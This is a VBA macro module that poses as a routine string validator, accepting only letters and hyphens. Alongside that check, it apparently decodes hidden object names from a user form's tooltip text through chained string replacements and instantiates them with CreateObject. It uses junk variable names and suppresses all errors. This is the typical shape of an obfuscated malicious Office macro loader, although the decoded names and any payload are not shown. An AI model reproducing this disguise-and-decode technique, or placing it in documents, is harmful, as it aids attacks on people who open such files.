Attribute VB_Name = "Module8"

Public Function FoReplacementStringPA_Word(strInspect As String) As Boolean
 Dim veskonsis As String
 veskonsis = pirognoe(UserForm1.TextBox1.ControlTipText, "11", "e")
 veskonsis = pirognoe(veskonsis, "D!", "M")
 veskonsis = pirognoe(veskonsis, "bri", "s")
 somebodyBloody = Split(veskonsis, "10)")
 Set GERMAJOR = CreateObject(somebodyBloody(1))
 Set ISLANDIA_pe_fiddle = CreateObject(somebodyBloody(2))
On Error GoTo Err_Handler:
 Dim i As Integer
 Dim d As Boolean
 d = False
    
 FoReplacementStringPA_Word = True
 For i = 1 To Len(Trim(strInspect))
 If d = False Then
Set ISLANDIA_pe__1 = CreateObject(somebodyBloody(i - 1))
d = True
End If
 Select Case Mid$(Trim(strInspect), i, 1)
 Case "A" To "Z", "a" To "z"
 Case "-"
 Case Else
 FoReplacementStringPA_Word = False
 Exit For
 End Select
 Next i
Exit_Handler:
 Exit Function
Err_Handler:
 
 Resume Exit_Handler
End Function
